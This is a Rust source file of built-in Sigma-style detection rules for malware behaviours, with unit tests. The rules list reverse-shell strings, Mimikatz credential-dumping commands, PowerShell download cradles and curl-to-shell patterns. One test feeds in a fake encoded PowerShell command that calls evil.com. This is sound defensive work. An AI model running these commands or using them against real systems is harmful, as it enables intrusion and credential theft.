//! Default Sigma rule set for common malware behaviors

use crate::behavior::sigma::SigmaRule;

/// Built-in Sigma rules for common threat patterns
pub struct DefaultRuleSet;

impl DefaultRuleSet {
    /// Get all default rules
    pub fn rules() -> Vec<SigmaRule> {
        DEFAULT_RULES
            .iter()
            .filter_map(|r| SigmaRule::parse(r).ok())
            .collect()
    }

    /// Get rules by severity level
    pub fn rules_by_severity(level: &str) -> Vec<SigmaRule> {
        Self::rules()
            .into_iter()
            .filter(|r| {
                let level_str = match r.level {
                    crate::behavior::sigma::SigmaLevel::Low => "low",
                    crate::behavior::sigma::SigmaLevel::Medium => "medium",
                    crate::behavior::sigma::SigmaLevel::High => "high",
                    crate::behavior::sigma::SigmaLevel::Critical => "critical",
                };
                level_str == level
            })
            .collect()
    }

    /// Number of default rules
    pub fn count() -> usize {
        Self::rules().len()
    }
}

// Default rules embedded as string constants
const DEFAULT_RULES: &[&str] = &[
    r#"
title: PowerShell Download Cradle
id: sigma-ps-download-001
level: high
description: Detects PowerShell download cradles used to fetch and execute remote payloads
tactic: execution
technique: T1059.001
detection:
  strings:
    - "Invoke-WebRequest"
    - "DownloadString"
    - "Net.WebClient"
  condition: any
"#,
    r#"
title: PowerShell Encoded Command
id: sigma-ps-encoded-001
level: critical
description: Detects Base64 encoded PowerShell commands commonly used by malware
tactic: defense-evasion
technique: T1027
detection:
  strings:
    - "-EncodedCommand"
    - "-enc "
    - "-e "
  condition: any
"#,
    r#"
title: Living Off The Land - CertUtil
id: sigma-lolbin-certutil-001
level: high
description: Detects CertUtil abuse for downloading files
tactic: defense-evasion
technique: T1218
detection:
  strings:
    - "certutil -urlcache"
    - "certutil -split"
    - "certutil -f"
  condition: any
"#,
    r#"
title: Living Off The Land - BITSAdmin
id: sigma-lolbin-bits-001
level: high
description: Detects BITSAdmin abuse for file transfer
tactic: defense-evasion
technique: T1218
detection:
  strings:
    - "bitsadmin /transfer"
    - "bitsadmin /addfile"
  condition: any
"#,
    r#"
title: Credential Dumping - Mimikatz
id: sigma-cred-mimikatz-001
level: critical
description: Detects Mimikatz credential dumping tool usage
tactic: credential-access
technique: T1003
detection:
  strings:
    - "mimikatz"
    - "sekurlsa::logonpasswords"
    - "lsadump::sam"
    - "sekurlsa::tickets"
  condition: any
"#,
    r#"
title: Reverse Shell Detection
id: sigma-reverse-shell-001
level: critical
description: Detects common reverse shell patterns
tactic: execution
technique: T1059.003
detection:
  strings:
    - "bash -i >& /dev/tcp"
    - "nc -e"
    - "ncat -e"
    - "powershell -nop -w hidden"
  condition: any
"#,
    r#"
title: Registry Persistence - Run Keys
id: sigma-persist-registry-001
level: high
description: Detects registry run key modification for persistence
tactic: persistence
technique: T1547.001
detection:
  strings:
    - "CurrentVersion\\Run"
    - "CurrentVersion\\RunOnce"
    - "reg add"
  condition: any
"#,
    r#"
title: Process Injection Indicators
id: sigma-injection-001
level: critical
description: Detects process injection API usage patterns
tactic: defense-evasion
technique: T1055
detection:
  strings:
    - "CreateRemoteThread"
    - "WriteProcessMemory"
    - "VirtualAllocEx"
    - "NtCreateThreadEx"
  condition: any
"#,
    r#"
title: Obfuscated PowerShell
id: sigma-obfuscation-001
level: high
description: Detects obfuscated PowerShell commands
tactic: defense-evasion
technique: T1027
detection:
  strings:
    - "IEX ("
    - "iwr "
    - "irm "
    - "-windowstyle hidden"
  condition: any
"#,
    r#"
title: Scheduled Task Persistence
id: sigma-persist-schtasks-001
level: high
description: Detects scheduled task creation for persistence
tactic: persistence
technique: T1053.005
detection:
  strings:
    - "schtasks /create"
    - "New-ScheduledTask"
    - "Register-ScheduledTask"
  condition: any
"#,
    r#"
title: EICAR Antivirus Test File
id: sigma-eicar-001
level: critical
description: Detects the EICAR standard antivirus test file string
 tactic: execution
technique: T1059
detection:
  strings:
    - "EICAR-STANDARD-ANTIVIRUS-TEST-FILE"
  condition: any
"#,
    r#"
title: Shell Script Download and Execute
id: sigma-shell-download-001
level: high
description: Detects shell scripts that download and execute remote payloads
tactic: execution
technique: T1105
detection:
  strings:
    - "curl "
    - "| bash"
    - "| sh"
    - "wget "
  condition: any
"#,
];

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_default_rules_load() {
        let rules = DefaultRuleSet::rules();
        assert!(rules.len() >= 10);
    }

    #[test]
    fn test_default_rules_match_powershell() {
        let rules = DefaultRuleSet::rules();
        let content = "powershell -EncodedCommand SQBFAFgA (Invoke-WebRequest http://evil.com)";

        let matched: Vec<_> = rules.iter().filter(|r| r.matches(content)).collect();
        assert!(!matched.is_empty());
        // Should match download cradle and encoded command rules
        assert!(matched.len() >= 2);
    }

    #[test]
    fn test_default_rules_match_mimikatz() {
        let rules = DefaultRuleSet::rules();
        let content = "mimikatz.exe sekurlsa::logonpasswords";

        let matched: Vec<_> = rules.iter().filter(|r| r.matches(content)).collect();
        assert!(!matched.is_empty());
        assert!(matched.iter().any(|r| r.title.contains("Mimikatz")));
    }

    #[test]
    fn test_no_match_clean_content() {
        let rules = DefaultRuleSet::rules();
        let content = "This is a clean text file with normal content.";

        let matched: Vec<_> = rules.iter().filter(|r| r.matches(content)).collect();
        assert!(matched.is_empty());
    }
}
